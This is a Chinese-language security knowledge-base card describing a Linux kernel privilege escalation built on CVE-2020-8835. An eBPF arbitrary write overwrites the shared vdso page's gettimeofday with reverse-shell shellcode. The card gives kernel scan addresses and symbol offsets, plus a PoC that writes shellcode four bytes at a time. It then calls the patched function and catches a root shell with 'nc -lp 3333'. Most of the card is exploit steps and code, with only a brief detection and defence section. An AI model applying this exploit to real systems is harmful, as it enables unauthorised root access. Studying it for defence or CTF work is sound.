---
id: binary-pwn-kernel-vdso-page-hijack-gettimeofday-shellcode-lpe
title: 内核任意写劫持 vdso 页：改 gettimeofday 为反弹 shell shellcode，用户态调用 vdso 触发提权收尾
type: scenario
domain: binary
path: binary/pwn/kernel
technique: vdso-page-hijack-gettimeofday-shellcode-lpe
tags:
- pwn
- kernel
- linux-kernel
- vdso
- arbitrary-write
- cve-2020-8835
- privilege-escalation
- shellcode
cve:
- CVE-2020-8835
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1000
  verified_at: '2026-11-22T00:11:20+08:00'
  notes: 已对照原文与图片核对：vdso 定位（0xffffffff822b0000 起按 0x1000 扫描、ELF 魔数 0x464c457f 且 i+0x2f8==0x74746567）、IDA 符号偏移（gettimeofday 0x730/clock_gettime 0x7e0/time 0x7c0/getcpu 0x8e0）、劫持前后用户态字节对比、fork+getauxval+0x730 调用与 nc -lp 3333 收到 root shell 均一致；按 shellcode 字节纠正了非 root/父进程分支的实际行为（回退执行 gettimeofday 系统调用后返回，并非 exit）。同 CVE 的 prctl/poweroff 与 comm/cred 两条收尾已被既有 verified 卡覆盖，merge 合理。未复跑 PoC。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-vdso-page-hijack-gettimeofday-shellcode-lpe/
draft: false
kb_aliases:
- 劫持vdso提权
- vdso 覆写 gettimeofday
- CVE-2020-8835 另类提权
- vdso physical page kernel alias overwrite
- getauxval AT_SYSINFO_EHDR 0x730
---

## 一句话结论

拿到内核任意地址读写（如 CVE-2020-8835 eBPF verifier 漏洞给出的 `bpf_update_elem` 越界写）后，可直接覆盖内核侧 vdso 镜像页——该物理页同时映射在用户空间（r-x）与内核空间（rw）——把其中 `gettimeofday` 函数（在 ELF 页内偏移 0x730）改成反弹 shell shellcode；此后进程调用用户态 `vdso` 的 `gettimeofday` 即执行注入代码，shellcode 以 `getuid()==0` 为门槛 fork 并连回 3333 端口，原文环境取得 uid=0 的 root shell。

## 原理

- vdso 是"一个物理页"：同一份 ELF 镜像页被映射到每个进程的用户空间（可读可执行，`/proc/self/maps` 中 `[vdso]`），内核镜像里也保存/映射着同源页面（内核态可读可写）。内核侧用任意写修该页，等价于改所有进程用户侧执行的 vdso 代码。
- 定位：用户侧 `getauxval(AT_SYSINFO_EHDR)` 给出 vdso 基址；对照 ELF 中 `gettimeofday` 符号偏移（原文 0x2f8 处为字符串、函数在 0x730）。内核侧在 `0xffffffff822b0000` 起按 0x1000 步进扫描：先读 4 字节等于 `0x464c457f`（ELF 魔数），再读 `i+0x2f8` 等于 `0x74746567`（"gett"）即命中 vdso 页（原文地址 `0xffffffff822c0000`）。
- 改写：用任意写原语按 4 字节粒度把 shellcode 写到 `vdso_addr+0x730+4*i`（原文 `bpf_update_elem` 每次写 4 字节）。shellcode 先 `getuid()`，非 0 时回退执行原 `gettimeofday` 系统调用后返回（保持非 root 进程的正常调用行为）；为 0 则 `fork`，父进程同样回退 `gettimeofday` 后返回，子进程 `socket/connect(127.0.0.1:3333)` 后 `dup2` 三个标准 fd 并 `execve("/bin/sh")` 反弹 shell。
- 触发：原文 PoC `fork()` 子进程，子进程 `gettimeofday_addr = 0x730 + getauxval(AT_SYSINFO_EHDR)` 并直接调用该函数，父进程 `system("nc -lp 3333")` 等待；截图中获得 `uid=0(root) gid=0(root)` 的 shell。
- 触发上下文注意：该 shellcode 只在 `getuid()==0` 时真正反弹，因此有效利用依赖"以 root 身份执行的进程调用被改写的 vdso 函数"；原文未展开说明是哪个 root 上下文命中（其 PoC 子进程调用 + qemu 环境得到 root 结果），复现时需按目标环境确认调用方身份，故 confidence 记 medium。
- 版本：手法依赖"内核可写、用户可执行"的 vdso 共享页与任意地址写原语；原文基于 CVE-2020-8835（Linux eBPF verifier）环境。

## 触发条件

- 已有内核任意地址写（本例为 CVE-2020-8835 eBPF verifier 越界写；任何能改内核内存的原语均可）。
- 能读取内核内存以定位 vdso 镜像页（ELF 魔数 + gettimeofday 字符串），或已知目标内核的 vdso 地址。
- 目标 vdso 物理页在内核态可写（旧内核常见）；有 root 上下文进程会调用 gettimeofday/vdso。
- 仅用于授权测试/CTF。

## 利用步骤

1. 用任意读在 `0xffffffff822b0000` 起始范围内按 0x1000 扫描 `0x464c457f`（ELF）且 `+0x2f8` 命中 "gett" 的页，得到内核 vdso 地址（原文 `0xffffffff822c0000`）。
2. 用 IDA/objdump 或用户侧 dump 确认 `gettimeofday` 在页内偏移 0x730（其它符号：clock_gettime 0x7e0、time 0x7c0、getcpu 0x8e0、__vdso_* 等）。
3. 把 shellcode 按 4 字节小端写入 `vdso_addr+0x730+4*i`；写入前后可用用户态程序读 `getauxval(AT_SYSINFO_EHDR)+0x730` 的字节验证劫持是否生效。
4. 触发：原文 `fork()`，子进程按 `0x730 + getauxval(AT_SYSINFO_EHDR)` 调用被改函数，父进程 `nc -lp 3333` 接收反弹 shell。
5. 在 root 上下文调用发生时获得 root shell；按环境调整 shellcode 的 gate/端口。

## PoC

```c
// 任意写 4 字节：exp_buf[0] = 目标值-1 的写法见原文（bpf 任意写原语）
exp_buf[0] = 0x31485390-1;  bpf_update_elem(0, exp_buf, exp_mapfd, vdso_addr+0x730+0x4*0);
exp_buf[0] = 0x0f66b0c0-1;  bpf_update_elem(0, exp_buf, exp_mapfd, vdso_addr+0x730+0x4*1);
/* ... 逐 4 字节写入整段 gettimeofday shellcode ... */

if (fork() == 0) {
    void (*gettimeofday_addr)() = (void(*)())(0x730 + getauxval(AT_SYSINFO_EHDR));
    gettimeofday_addr();      // 用户态调用被改写的 vdso 函数
    exit(-1);
}
system("nc -lp 3333");        // 接收 root 反弹 shell
```

用户态验证：

```c
unsigned long vdso = getauxval(AT_SYSINFO_EHDR);
/* 打印 vdso+0x730 起 0x100 字节，与原始 vdso 对比可见已被 shellcode 覆盖 */
```

## 变体与关联

- 同一 CVE-2020-8835 的其它收尾：LSM `security_hook_heads.task_prctl` hook→`__orderly_poweroff`→`poweroff_cmd`（见 [[binary-pwn-kernel-ebpf-scalar-min-max-add-overflow-lsm-poweroff]]）；按 comm 扫描 `task_struct`→`cred` 改权限（见 [[binary-pwn-kernel-task-struct-comm-scan-init-cred-lpe]]）。
- 可改其它 vdso 函数（clock_gettime/time/getcpu）或其它"内核写、用户执行"映射页（vsyscall 等），触发点随之变化。
- 爆破内核地址易 page fault 崩溃时，原文用 gdb batch 脚本扫描候选地址（`x/s` 输出到文件再筛选 ELF 字符串）缩小范围。

## 检测与防御

- 检测：内核 vdso 镜像页（ELF 魔数页）内容与只读模板不一致；`[vdso]` 页出现非原始字节；异常进程对 3333 等端口的反连；`bpf_update_elem` 等 eBPF 接口异常写内核地址。
- 防御：修复 eBPF verifier 漏洞、限制非特权 eBPF、vdso 页只读保护（内核侧 RO/NX）、KASLR + 页表隔离；升级到移除/加固相关映射的内核版本。
